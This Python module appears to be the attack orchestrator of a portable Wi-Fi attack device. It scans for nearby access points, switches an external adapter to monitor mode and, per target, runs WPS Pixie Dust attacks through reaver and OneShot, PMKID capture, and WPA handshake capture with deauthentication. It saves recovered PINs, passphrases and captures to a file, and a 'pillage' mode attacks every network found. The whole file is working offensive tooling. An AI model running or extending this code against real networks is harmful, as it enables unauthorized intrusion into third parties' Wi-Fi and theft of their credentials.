# -*- coding: utf-8 -*-
"""Native attack orchestrator — replaces the old wifite2 driver.

Resolves a target list (multi-BSSID include/exclude + band filter), brings the
external adapter into monitor mode once, then runs WPS pixie and/or WPA capture
per target, emitting the same status_cb dict shapes ui/screens.py already knows.
Capture-only: handshakes are saved and recorded (psk=None); cracking is manual.
"""
import subprocess
import shutil
import time

import config
from attack import interface as iface_mod
from attack import oneshot_wps
from attack import scanner as sc
from attack import tools, wpa, wps
from attack import wps_log
from attack.model import AttackRequest, AttackResult, AttackEvent, EventType
from cracked_store import load_cracked, save_cracked

try:
    from attack import pmkid as pmkid_mod
except Exception:  # noqa: BLE001
    pmkid_mod = None


# ---------------------------------------------------------------------------
# Request building
# ---------------------------------------------------------------------------
def _band_of(channel):
    try:
        ch = int(channel)
    except (ValueError, TypeError):
        return None
    return "2" if ch <= 14 else "5"


def _attacks_for(preset):
    """Which attacks to run + optional WPS-time override, from a preset or config."""
    if preset is not None:
        return set(preset.get("attacks", [])), preset.get("wps_time")
    attacks = set()
    if config.opt_bool(config.attack_modes, "WPA", True):
        attacks.add("wpa")
    if config.opt_bool(config.attack_modes, "WPS Pixie", True):
        attacks.add("wps")
    if config.opt_bool(config.attack_modes, "PMKID", False):
        attacks.add("pmkid")
    return attacks, None


# preset key -> (container name, option name). A preset is a self-contained
# recipe: any key present overrides that option on a COPY of the config for this
# run only (live config is never touched).
_PRESET_MAP = {
    "wps_time":    ("timing", "WPS Timeout"),
    "wpa_time":    ("timing", "WPA Timeout"),
    "num_deauths": ("timing", "Num Deauths"),
    "deauth_sec":  ("timing", "Deauth Sec"),
    "deauth":      ("attack_modes", "Deauth"),
    "tool":        ("attack_modes", "WPS Tool"),
    "ignore_locks": ("attack_modes", "Ignore Locks"),
    "oneshot_max": ("attack_modes", "OneShot Max"),
    "band":        ("filters", "Band"),
    "max_targets": ("filters", "Max Targets"),
    "min_signal":  ("filters", "Min Signal"),
    "ignore_cracked": ("filters", "Ignore Cracked"),
}


def _set_opt(container, name, value):
    for o in container:
        if o.get("name") == name:
            o["state"] = value
            return


def _apply_preset_overrides(preset, snapshots):
    """Stamp preset keys onto the copied snapshots. `snapshots` is a dict of
    container-name -> list-of-option-dicts."""
    if not preset:
        return
    for key, (container, opt_name) in _PRESET_MAP.items():
        if key in preset:
            _set_opt(snapshots[container], opt_name, preset[key])


def build_request(iface, preset=None):
    attacks, _ = _attacks_for(preset)
    snapshots = {
        "attack_modes": [dict(x) for x in config.attack_modes],
        "timing": [dict(x) for x in config.timing],
        "filters": [dict(x) for x in config.filters],
    }
    _apply_preset_overrides(preset, snapshots)
    band = config.opt_state(snapshots["filters"], "Band", "Both")
    bands = {"2.4": "2", "5": "5"}.get(band, "both")
    return AttackRequest(
        interface=iface_mod.iface_name(iface),
        preset=preset,
        target_bssids=list(config.Runtime.target_bssids),
        exclude_bssids=list(config.Runtime.excluded_bssids),
        exclude_essids=list(config.Runtime.excluded_essids),
        bands=bands,
        attacks=attacks,
        attack_modes=snapshots["attack_modes"],
        timing=snapshots["timing"],
        filters=snapshots["filters"],
    )


# ---------------------------------------------------------------------------
# Target resolution
# ---------------------------------------------------------------------------
def _as_target(net):
    return {"essid": net.get("essid"),
            "bssid": config._norm_bssid(net.get("bssid")) or net.get("bssid"),
            "channel": net.get("channel"), "signal": net.get("signal"),
            "wps": net.get("wps")}


def _filtered(nets, req, preset=None):
    cracked_bssids = set()
    if config.opt_bool(req.filters, "Ignore Cracked", False):
        cracked_bssids = {
            config._norm_bssid(e.get("bssid"))
            for e in load_cracked() if e.get("psk")}
    min_sig = config.opt_int(req.filters, "Min Signal", None)
    runtime_excl = {config._norm_bssid(b) for b in (req.exclude_bssids or [])}
    runtime_excl |= config.excluded_bssids()
    runtime_excl_essid = {(e or "").strip().upper()
                          for e in (req.exclude_essids or [])}
    out = []
    for n in nets:
        b = config._norm_bssid(n.get("bssid"))
        if not b:
            continue
        # Hardcoded + runtime excludes — match by normalized BSSID first.
        if b in runtime_excl or config.is_excluded_net(n):
            try:
                from attack import tools
                tools.log("skip excluded %s (%s)" % (
                    b, n.get("essid") or "?"))
            except Exception:  # noqa: BLE001
                pass
            continue
        essid = (n.get("essid") or "").strip()
        if essid.upper() in runtime_excl_essid:
            continue
        if b in cracked_bssids:
            continue
        if req.bands != "both" and _band_of(n.get("channel")) not in (None, req.bands):
            continue
        # WPA handshake / PMKID only exist on encrypted networks — open (and
        # WEP) APs have no WPA handshake to capture, so skip them when only
        # those attacks are running. WPS can still apply on open nets.
        if not (req.attacks - {"wpa", "pmkid"}):
            if n.get("enc") in ("OPEN", "WEP"):
                continue
        # Missing signal must not count as -100 (was wiping whole Rush lists).
        sig = n.get("signal")
        if min_sig is not None and sig is not None and sig < min_sig:
            continue
        out.append(n)
    return out


def _order_targets(nets, req):
    """When WPS is enabled, put known-WPS APs first; never drop unknowns."""
    if "wps" in req.attacks:
        return sc.sort_wps_first(nets)
    return sc.sort_by_signal(nets)


def _resolve_targets(iface_name, req, preset, status_cb, stop_flag):
    """Return a list of target dicts. Uses the multi-select include list when
    present, otherwise scans for `scan` seconds and takes everything found."""
    from attack import tools as _tools
    if req.target_snapshot is not None:
        nets = _order_targets(_filtered(req.target_snapshot, req, preset), req)
        cap = config.opt_int(req.filters, "Max Targets", None)
        if cap:
            nets = nets[:cap]
        return [_as_target(n) for n in nets]
    scan_map = {config._norm_bssid(n.get("bssid")): n
                for n in config.Runtime.last_scan}
    if req.target_bssids:
        chosen = [scan_map[b] for b in (
            config._norm_bssid(x) for x in req.target_bssids) if b in scan_map]
        kept = _order_targets(_filtered(chosen, req, preset), req)
        if kept:
            return [_as_target(n) for n in kept]
        # Stale selection or filters removed everything — don't die with
        # "no targets"; fall through to a fresh scan.
        _tools.log(
            "targets: selection empty (map=%d chosen=%d) — rescanning"
            % (len(scan_map), len(chosen)))

    if config.Runtime.target_bssid and not req.target_bssids:
        # single picked target (only when multi-list is empty)
        one = scan_map.get(config._norm_bssid(config.Runtime.target_bssid), {
            "essid": config.Runtime.target_essid,
            "bssid": config.Runtime.target_bssid,
            "channel": config.Runtime.target_channel})
        # Still honor hardcoded excludes for a manually picked target.
        if config.is_excluded_net(one):
            return []
        return [_as_target(one)]
    # Quick Attack / pillage: scan then take all.
    dur = int((preset or {}).get("scan", config.opt_int(req.timing, "Scan Time", 30)))
    if status_cb:
        status_cb({"type": "message", "text": "scanning %ds..." % dur})

    def _scan_progress(nets):
        if status_cb:
            found = [{"essid": n.get("essid") or n.get("bssid"),
                      "bssid": n.get("bssid"),
                      "signal": n.get("signal"),
                      "channel": n.get("channel"),
                      "wps": n.get("wps")} for n in nets]
            status_cb({"type": "scan", "targets": len(nets), "found": found})

    nets = sc.scan(iface_name, duration=dur, progress_cb=_scan_progress,
                   stop_flag=stop_flag)
    if not nets and config.Runtime.last_scan:
        # Fresh iw scan often times out on a wedged USB stick; reuse last good
        # Scan & Attack / prior Rush list so we don't die with "no targets".
        _tools.log("targets: fresh scan empty — reusing last_scan=%d"
                   % len(config.Runtime.last_scan))
        nets = list(config.Runtime.last_scan)
    else:
        config.Runtime.last_scan = nets
    raw_n = len(nets)
    nets = _order_targets(_filtered(nets, req, preset), req)
    _tools.log("targets: scan=%d after_filter=%d band=%s min_sig=%s"
               % (raw_n, len(nets), req.bands,
                  config.opt_int(req.filters, "Min Signal", None)))
    cap = config.opt_int(req.filters, "Max Targets", None)
    if cap:
        nets = nets[:cap]
    return [_as_target(n) for n in nets]


# ---------------------------------------------------------------------------
# Plan preview (for ui CommandPreview)
# ---------------------------------------------------------------------------
def plan_lines(req, n_targets):
    """Pre-flight plan — the REAL values for this run, read straight from the
    request (which already has the launching preset's overrides applied). Each
    line reflects only the attacks that will actually run."""
    band = {"2": "2.4GHz", "5": "5GHz", "both": "2.4+5GHz"}[req.bands]
    lines = ["iface: %s" % req.interface, "band: %s" % band]
    if req.interface == 'wifit3':
        lines[0] = "engine: wifit3 userspace (RTL8822BU)"
    if "wps" in req.attacks:
        pf = req.preset or {}
        if req.interface == 'wifit3':
            lines.append("WPS pixie wifit3 %ss (offline PIN, verify online)" %
                         config.opt_int(req.timing, "WPS Timeout", 180))
        elif pf.get("oneshot_only"):
            lines.append("WPS OneShot %ss" %
                         config.opt_int(req.timing, "WPS Timeout", 180))
        else:
            lines.append("WPS pixie %s %ss" % (
                config.opt_state(req.attack_modes, "WPS Tool", "reaver"),
                config.opt_int(req.timing, "WPS Timeout", 180)))
    if "pmkid" in req.attacks:
        lines.append("PMKID %ss (clientless)" %
                     config.opt_int(req.timing, "WPA Timeout", 300))
    if "wpa" in req.attacks:
        wpa_t = config.opt_int(req.timing, "WPA Timeout", 300)
        if config.opt_bool(req.attack_modes, "Deauth", True):
            lines.append("WPA %ss deauth x%d" % (
                wpa_t, config.opt_int(req.timing, "Num Deauths", 5)))
        else:
            lines.append("WPA %ss passive" % wpa_t)
    if not (req.attacks & {"wps", "wpa", "pmkid"}):
        lines.append("survey only (no attack)")
    lines.append("targets: %s" % (n_targets if n_targets else "scan"))
    return lines


# ---------------------------------------------------------------------------
# NetworkManager handoff (same behaviour as the old attacker.py)
# ---------------------------------------------------------------------------
def _nm_set_managed(iface_name, managed):
    nmcli = shutil.which("nmcli") or "/usr/bin/nmcli"
    try:
        subprocess.run([nmcli, "device", "set", iface_name, "managed",
                        "yes" if managed else "no"],
                       capture_output=True, timeout=8)
    except Exception:  # noqa: BLE001
        pass


def _record_capture(essid, bssid, cap=None, psk=None, typ="WPA", pin=None,
                    channel=None):
    """Persist a capture/crack to cracked.json (dedup by normalized BSSID)."""
    entries = load_cracked()
    want = config._norm_bssid(bssid)
    for e in entries:
        if config._norm_bssid(e.get("bssid")) == want:
            if cap:
                e["cap"] = cap
            if psk and not e.get("psk"):
                e["psk"] = psk
            if pin and not e.get("pin"):
                e["pin"] = pin
            if channel and not e.get("channel"):
                e["channel"] = channel
            if essid and (not e.get("essid") or
                          e.get("essid") == e.get("bssid")):
                e["essid"] = essid
            save_cracked(entries)
            return
    entries.append({"type": typ, "date": int(time.time()), "essid": essid,
                    "bssid": want or bssid, "pin": pin, "psk": psk, "cap": cap,
                    "channel": channel})
    save_cracked(entries)


def _ensure_mon(iface, iface_name, mon, status_cb):
    """If the USB card vanished, recover + re-enter monitor. Returns
    (iface, iface_name, mon) or (None, None, None) if dead."""
    if any(n == iface_name or n.startswith(iface_name)
           for n, _ in iface_mod.get_interfaces()):
        return iface, iface_name, mon
    if status_cb:
        status_cb({"type": "message", "text": "usb recover..."})
    recovered = iface_mod.recover_external_usb(wait=3.0, force=True)
    if not recovered:
        if status_cb:
            status_cb({"type": "message", "text": "usb dead-replug"})
        return None, None, None
    iface = recovered
    iface_name = iface_mod.iface_name(iface)
    mon = iface_mod.enable_monitor(iface_name) or iface_name
    config.Runtime.monitor_iface = mon
    _nm_set_managed(iface_name, False)
    return iface, iface_name, mon


def _retry_pending_oneshot(pending, pending_getpsk, mon, iface, iface_name,
                           req, emit, status_cb, stop_flag, results):
    """Post-list OneShot-C pixie pass for reaver-missed APs.

    OneShot needs managed mode (wpa_supplicant); the monitor->managed->monitor
    toggle is what hard-wedges the RTL8822BU. So instead of per-AP fallback, the
    whole batch runs here at the END of the run with a SINGLE mode switch: the
    card only leaves monitor once, after reaver pixie has covered every target.
    PIN-without-PSK results are handed to the GETPSK retry pass that follows.
    """
    if not pending:
        return 0
    if results.get("cancelled") or (stop_flag and stop_flag.is_set()):
        return 0
    pending = sorted(
        pending, key=lambda it: (it.get("target") or {}).get("signal") or -999,
        reverse=True)
    if status_cb:
        status_cb({"type": "message",
                   "text": "OneShot %d..." % len(pending)})
    tools.log("oneshot-pass n=%d" % len(pending))
    run_id = results.get("run_id")
    got = 0
    total = len(pending)
    attempts = 0
    oneshot_max = config.opt_int(req.attack_modes, "OneShot Max", 0)
    managed = None
    try:
        for i, item in enumerate(pending, 1):
            if oneshot_max and attempts >= oneshot_max:
                tools.log("oneshot-pass capped at %d (card wedges under "
                          "managed mode)" % oneshot_max)
                break
            if stop_flag and stop_flag.is_set():
                results["cancelled"] = True
                break
            iface, iface_name, mon = _ensure_mon(iface, iface_name, mon,
                                                 status_cb)
            if not mon:
                results["failed"].append(item.get("essid") or "?")
                break
            t = item["target"]
            emit(AttackEvent(EventType.TARGET, essid=t.get("essid"),
                             bssid=t.get("bssid"), current=i, total=total))
            if managed is None:
                managed = wps.to_managed(mon, iface_name or mon)
                if not managed:
                    tools.log("oneshot-pass stopped: no external managed iface")
                    break
                # The monitor->managed flip can let NetworkManager re-grab the
                # external iface; a NM-owned wlan1 fights OneShot's own
                # wpa_supplicant mid-WPS (CTRL-EVENT-DISCONNECTED reason=1).
                # Re-assert unmanaged right before the OneShot batch runs.
                _nm_set_managed(managed, False)
            attempts += 1
            r = wps.oneshot_attempt(managed, t, req, emit, stop_flag,
                                    run_id=run_id)
            if r.get("ok"):
                got += 1
                results["win_oneshot"] = results.get("win_oneshot", 0) + 1
                essid = r.get("essid") or t.get("essid") or "?"
                bssid = r.get("bssid") or t.get("bssid")
                pin = r.get("pin")
                psk = r.get("psk")
                results["cracked"].append(
                    {"essid": essid, "psk": psk or pin, "bssid": bssid,
                     "pin": pin})
                _record_capture(essid, bssid, psk=psk, pin=pin, typ="WPS",
                                channel=t.get("channel"))
                emit(AttackEvent(EventType.CRACKED, essid=essid, bssid=bssid,
                                 credential=psk or pin, pin=pin))
                tools.log("oneshot-pass ok %s %s" % (bssid, essid))
                if psk:
                    results["psk_inline"] = results.get("psk_inline", 0) + 1
                else:
                    results["pin_only"] = results.get("pin_only", 0) + 1
                    pending_getpsk.append({
                        "target": t, "pin": pin,
                        "essid": essid, "bssid": bssid})
            else:
                tools.log("oneshot-pass miss %s %s (%s)"
                          % (r.get("bssid"), r.get("essid"), r.get("reason")))
    finally:
        if managed:
            # oneshot leaks its wpa_supplicant (oneshot.c quit() is never
            # called) — kill it before any mode change or next tool.
            oneshot_wps.kill_leftover_wpas(managed)
            if pending_getpsk:
                # GETPSK retry pass needs monitor mode; switch once.
                new_mon = wps.to_monitor(iface_name or managed or mon)
                if new_mon:
                    mon = new_mon
                    config.Runtime.monitor_iface = new_mon
            else:
                # Leave the radio in managed mode and let the orchestrator
                # cleanup see it is already managed (no extra mode flip).
                config.Runtime.monitor_iface = None
                mon = None
    tools.log("oneshot-pass done ok=%d/%d" % (got, total))
    return got


def _retry_pending_getpsk(pending, mon, iface, iface_name, req, emit,
                          status_cb, stop_flag, results, skip_flag=None):
    """After the target list: one more GETPSK pass for PIN-without-PSK APs.

    Pixie often locks/rate-limits WPS; waiting until the list finishes gives
    the AP time to cool before reaver -p tries again.
    """
    if not pending:
        return 0
    if results.get("cancelled") or (stop_flag and stop_flag.is_set()):
        return 0
    cool = 45
    pending = sorted(
        pending,
        key=lambda it: (it.get("target") or {}).get("signal") or -999,
        reverse=True)
    if status_cb:
        status_cb({"type": "message",
                   "text": "GETPSK retry %d..." % len(pending)})
    tools.log("getpsk-retry pass n=%d cool=%ss" % (len(pending), cool))
    time.sleep(cool)

    tool = config.opt_state(req.attack_modes, "WPS Tool", "reaver")
    run_id = results.get("run_id")
    got = 0
    total = len(pending)
    for i, item in enumerate(pending, 1):
        if stop_flag and stop_flag.is_set():
            results["cancelled"] = True
            break
        iface, iface_name, mon = _ensure_mon(iface, iface_name, mon, status_cb)
        if not mon:
            results["failed"].append(item.get("essid") or "?")
            break

        t = item["target"]
        pin = item["pin"]
        essid = item["essid"]
        bssid = item["bssid"]
        emit(AttackEvent(EventType.TARGET, essid=essid, bssid=bssid,
                         current=i, total=total))
        emit(AttackEvent(EventType.PHASE, essid=essid, bssid=bssid,
                         phase="GETPSK", countdown=wps.GETPSK_TIMEOUT,
                         cd_max=wps.GETPSK_TIMEOUT, signal=t.get("signal")))
        t0 = time.time()
        psk = wps.recover_psk_on(mon, t, pin, emit, stop_flag, tool=tool,
                                 skip_flag=skip_flag)
        if skip_flag and skip_flag.is_set():
            skip_flag.clear()
            emit(AttackEvent(EventType.SKIPPED, essid=essid, bssid=bssid,
                             detail="skipped"))
            results["skipped"] = results.get("skipped", 0) + 1
            continue
        elapsed = time.time() - t0
        wps_log.method({
            "run_id": run_id, "bssid": bssid, "essid": essid,
            "ch": t.get("channel"), "sig": t.get("signal"),
            "method": "getpsk_retry", "result": "psk" if psk else "fail",
            "reason": "ok" if psk else "no psk", "pin": pin, "t": elapsed,
            "won": 1 if psk else 0, "upgraded": 1 if psk else 0,
        })
        if psk:
            got += 1
            results["psk_retry"] = results.get("psk_retry", 0) + 1
            emit(AttackEvent(EventType.CRACKED, essid=essid, bssid=bssid,
                             credential=psk, pin=pin))
            _record_capture(essid, bssid, psk=psk, pin=pin, typ="WPS",
                            channel=t.get("channel"))
            want = config._norm_bssid(bssid)
            for c in results["cracked"]:
                if config._norm_bssid(c.get("bssid")) == want:
                    c["psk"] = psk
                    break
            else:
                results["cracked"].append(
                    {"essid": essid, "psk": psk, "bssid": bssid, "pin": pin})
            tools.log("getpsk-retry ok %s %s" % (bssid, essid))
        else:
            tools.log("getpsk-retry miss %s %s" % (bssid, essid))
        time.sleep(1.0)
    tools.log("getpsk-retry done ok=%d/%d" % (got, total))
    return got


# ---------------------------------------------------------------------------
# Main entry
# ---------------------------------------------------------------------------
def run(iface, preset=None, progress_cb=None, status_cb=None, stop_flag=None,
        request=None, skip_flag=None):
    """Keep the LCD interface while accepting an explicit phone job snapshot."""
    from attack.jobs import radio_lock
    if not radio_lock.acquire(blocking=False):
        return AttackResult(ok=False, error="external radio is busy")
    try:
        return _run(iface, preset, progress_cb, status_cb, stop_flag, request,
                    skip_flag=skip_flag)
    finally:
        radio_lock.release()


def _run(iface, preset=None, progress_cb=None, status_cb=None, stop_flag=None,
         request=None, skip_flag=None):
    # Fast path: use the iface the UI already picked. Do NOT USB-recover here —
    # that was adding 10–20s to every Rush start.
    if not iface:
        iface = iface_mod.pick_external()
    if not iface:
        return AttackResult(ok=False, error="no external wifi", elapsed=0.0)

    req = request if request is not None else build_request(iface, preset=preset)
    preset = req.preset
    iface_name = req.interface
    start = time.time()

    def emit(ev):
        if not status_cb:
            return
        if ev.type == EventType.TARGET:
            status_cb({"type": "attack", "essid": ev.essid, "bssid": ev.bssid,
                       "current": ev.current, "total": ev.total})
        else:
            status_cb(ev.as_dict())

    run_id = wps_log.new_run_id()
    results = {"cracked": [], "handshakes": [], "failed": [], "cancelled": False,
               "run_id": run_id, "skipped": 0,
               "psk_inline": 0, "pin_only": 0,
               "win_reaver": 0, "win_oneshot": 0, "win_vendor": 0,
               "psk_getpsk": 0, "psk_retry": 0}
    getpsk_ok = 0
    tools.log("run-start run_id=%s preset=%s" % (
        run_id, (preset or {}).get("name") if preset else "config"))

    try:
        # Wifite runs with NetworkManager out of the way for the whole attack.
        # Unmanage before scanning/monitor so NM can't hop channels or reclaim
        # wlan0 during a mode transition.
        _nm_set_managed(iface_name, False)
        targets = _resolve_targets(iface_name, req, preset, status_cb, stop_flag)
        if not targets:
            return AttackResult(ok=False, error="scan empty",
                                monitor_iface=iface_name,
                                elapsed=time.time() - start)

        mon = iface_mod.enable_monitor(iface_name)
        if not mon:
            # Card may have wedged between scan and monitor — one recover retry.
            recovered = iface_mod.recover_external_usb(wait=3.0, force=True)
            if recovered:
                iface = recovered
                iface_name = iface_mod.iface_name(iface)
                mon = iface_mod.enable_monitor(iface_name)
            if not mon:
                if not iface_mod.pick_external():
                    err = ("External USB Wi-Fi adapter missing — "
                           "replug it or reboot the box")
                else:
                    err = "monitor mode failed on %s" % iface_name
                return AttackResult(ok=False, error=err,
                                    monitor_iface=iface_name,
                                    elapsed=time.time() - start)
        config.Runtime.monitor_iface = mon

        total = len(targets)
        # PIN found but GETPSK missed — retry after the full list (AP cool-down).
        pending_getpsk = []
        # reaver missed but the AP may still answer managed-mode WPS — OneShot
        # runs post-list so its mode-switch can't wedge the card mid-list.
        pending_oneshot = []
        pmkid_adapter_dead = False
        for i, t in enumerate(targets, 1):
            if stop_flag and stop_flag.is_set():
                results["cancelled"] = True
                break
            # If the USB card died mid-run, try recover before the next AP.
            if not any(n == iface_name or n.startswith(iface_name)
                       for n, _ in iface_mod.get_interfaces()):
                if status_cb:
                    status_cb({"type": "message", "text": "usb recover..."})
                recovered = iface_mod.recover_external_usb(wait=3.0, force=True)
                if not recovered:
                    results["failed"].append(t.get("essid") or "?")
                    if status_cb:
                        status_cb({"type": "message",
                                   "text": "usb dead-replug"})
                    break
                iface = recovered
                iface_name = iface_mod.iface_name(iface)
                mon = iface_mod.enable_monitor(iface_name) or iface_name
                config.Runtime.monitor_iface = mon
                _nm_set_managed(iface_name, False)

            emit(AttackEvent(EventType.TARGET, essid=t.get("essid"),
                             bssid=t.get("bssid"), current=i, total=total))

            if "wps" in req.attacks:
                if bool((req.preset or {}).get("oneshot_only")):
                    # OneShot-only: skip reaver pixie — the whole list goes to
                    # the post-list managed-mode OneShot pass.
                    pending_oneshot.append({"target": t})
                    if "pmkid" not in req.attacks and "wpa" not in req.attacks:
                        continue
                else:
                    r = wps.pixie(mon, t, req, emit, stop_flag,
                                  run_id=run_id, iface_name=iface_name,
                                  skip_flag=skip_flag)
                    if r.get("mon"):
                        mon = r["mon"]
                        config.Runtime.monitor_iface = mon
                    if r.get("cancelled"):
                        results["cancelled"] = True
                        break
                    if r.get("skipped"):
                        if skip_flag:
                            skip_flag.clear()
                        results["skipped"] = results.get("skipped", 0) + 1
                        emit(AttackEvent(EventType.SKIPPED, essid=t.get("essid"),
                                         bssid=t.get("bssid"), detail="skipped"))
                        continue
                    if r.get("ok"):
                        cred = r.get("psk") or r.get("pin")
                        results["cracked"].append({"essid": r["essid"], "psk": cred,
                                                  "bssid": r.get("bssid"),
                                                  "pin": r.get("pin")})
                        _record_capture(r["essid"], r["bssid"], psk=r.get("psk"),
                                        pin=r.get("pin"), typ="WPS",
                                        channel=t.get("channel"))
                        w = r.get("winner")
                        if w == "reaver_pixie":
                            results["win_reaver"] += 1
                        elif w == "oneshot_pixie":
                            results["win_oneshot"] += 1
                        elif w == "vendor_pin":
                            results["win_vendor"] += 1
                        if r.get("psk_from") == "getpsk":
                            results["psk_getpsk"] += 1
                        if r.get("psk"):
                            results["psk_inline"] += 1
                            continue
                        if r.get("pin"):
                            results["pin_only"] += 1
                            pending_getpsk.append({
                                "target": t, "pin": r["pin"],
                                "essid": r["essid"], "bssid": r["bssid"]})
                        # PIN-only: still try handshake below if WPA is enabled.
                    else:
                        # Monitor beacon detection can miss an AP that the
                        # managed-mode OneShot path still reaches (a6c50af).
                        if r.get("reason") != "no assoc":
                            pending_oneshot.append({"target": t})

            if "pmkid" in req.attacks and pmkid_mod and not pmkid_adapter_dead:
                # wifite-style: no rtw88 reload. hcxdumptool runs straight on the
                # monitor iface; full driver reloads hard-wedge the RTL8822BU.
                r = pmkid_mod.capture(mon, t, req, emit, stop_flag,
                                       skip_flag=skip_flag)
                if "mon" in r:
                    if r["mon"]:
                        # hcxdumptool leaves the iface in monitor; keep `mon`
                        # in sync (harmless when the name is unchanged).
                        mon = r["mon"]
                        config.Runtime.monitor_iface = mon
                    else:
                        # no monitor iface — adapter gone. Stop attempting
                        # PMKID for the rest of this run instead of retrying
                        # into a dead interface; wpa/wps below will hit the
                        # same USB-recovery path if they also need the card.
                        tools.log("pmkid: adapter gone — disabling PMKID "
                                  "for rest of run %s" % run_id)
                        pmkid_adapter_dead = True
                if r.get("skipped"):
                    if skip_flag:
                        skip_flag.clear()
                    results["skipped"] = results.get("skipped", 0) + 1
                    emit(AttackEvent(EventType.SKIPPED, essid=t.get("essid"),
                                     bssid=t.get("bssid"), detail="skipped"))
                    continue
                if r.get("ok"):
                    results["handshakes"].append({"essid": r["essid"],
                                                  "cap": r.get("hash")})
                    _record_capture(r["essid"], r["bssid"], cap=r.get("hash"),
                                    typ="PMKID", channel=t.get("channel"))
                    continue

            if "wpa" in req.attacks:
                r = wpa.capture(mon, t, req, emit, stop_flag,
                                skip_flag=skip_flag)
                if r.get("cancelled"):
                    results["cancelled"] = True
                    break
                if r.get("skipped"):
                    if skip_flag:
                        skip_flag.clear()
                    results["skipped"] = results.get("skipped", 0) + 1
                    emit(AttackEvent(EventType.SKIPPED, essid=t.get("essid"),
                                     bssid=t.get("bssid"), detail="skipped"))
                    continue
                if r.get("ok"):
                    results["handshakes"].append({"essid": r["essid"],
                                                  "cap": r.get("cap")})
                    _record_capture(r["essid"], r["bssid"], cap=r.get("cap"),
                                    channel=t.get("channel") or r.get("channel"))
                else:
                    results["failed"].append(r.get("essid"))

        if bool((req.preset or {}).get("oneshot", False)):
            _retry_pending_oneshot(
                pending_oneshot, pending_getpsk, mon, iface, iface_name, req,
                emit, status_cb, stop_flag, results)
        getpsk_ok = _retry_pending_getpsk(
            pending_getpsk, mon, iface, iface_name, req, emit, status_cb,
            stop_flag, results, skip_flag=skip_flag)
    finally:
        iface_mod.disable_monitor(config.Runtime.monitor_iface or iface_name)
        # In AP mode (preserve_management=True) leave the external radio
        # unmanaged — handing it to NetworkManager immediately after monitor
        # teardown races the rtw88 firmware transition and wedges the card.
        if not req.preserve_management:
            _nm_set_managed(iface_name, True)
        config.Runtime.monitor_iface = None
        # If the external card vanished mid-run, try one non-reboot recovery
        # (rtw88 reload / USB reset / USB port re-enable). Never schedule an
        # automatic reboot: the AP must stay up and recovery should succeed
        # without dropping the phone's connection.
        try:
            if not req.preserve_management and not iface_mod.pick_external():
                if not iface_mod.recover_external_usb(wait=3.0):
                    tools.log("usb still missing after attack — replug adapter or reboot")
        except Exception:  # noqa: BLE001
            pass
        # Restart NM so the internal wl0 reconnects to its home network (restores
        # SSH — monitor-mode churn on the external card disrupts NM's wl0).
        try:
            from network import connect as _net_connect
            _net_connect.restore_network(preserve_management=req.preserve_management)
        except Exception:  # noqa: BLE001
            pass

    from attack import tools as _tools
    pin_only_left = sum(
        1 for c in results["cracked"]
        if c.get("pin") and not c.get("psk"))
    _tools.log(
        "run-metric run_id=%s cracked=%d pin_only=%d hs=%d failed=%d "
        "cancelled=%s elapsed=%.1f preset=%s getpsk_retry=%d "
        "psk_inline=%d pin_queued=%d "
        "win_reaver=%d win_oneshot=%d win_vendor=%d "
        "psk_getpsk=%d psk_retry=%d"
        % (results.get("run_id"), len(results["cracked"]), pin_only_left,
           len(results["handshakes"]), len(results["failed"]),
           results["cancelled"], time.time() - start,
           (preset or {}).get("name") if preset else "config",
           getpsk_ok, results.get("psk_inline", 0),
           results.get("pin_only", 0),
           results.get("win_reaver", 0), results.get("win_oneshot", 0),
           results.get("win_vendor", 0), results.get("psk_getpsk", 0),
           results.get("psk_retry", 0)))

    return AttackResult(
        ok=not results["cancelled"],
        cancelled=results["cancelled"],
        cracked=results["cracked"],
        handshakes=results["handshakes"],
        failed=results["failed"],
        command=" · ".join(plan_lines(req, len(targets))),
        monitor_iface=iface_name,
        elapsed=time.time() - start,
    )
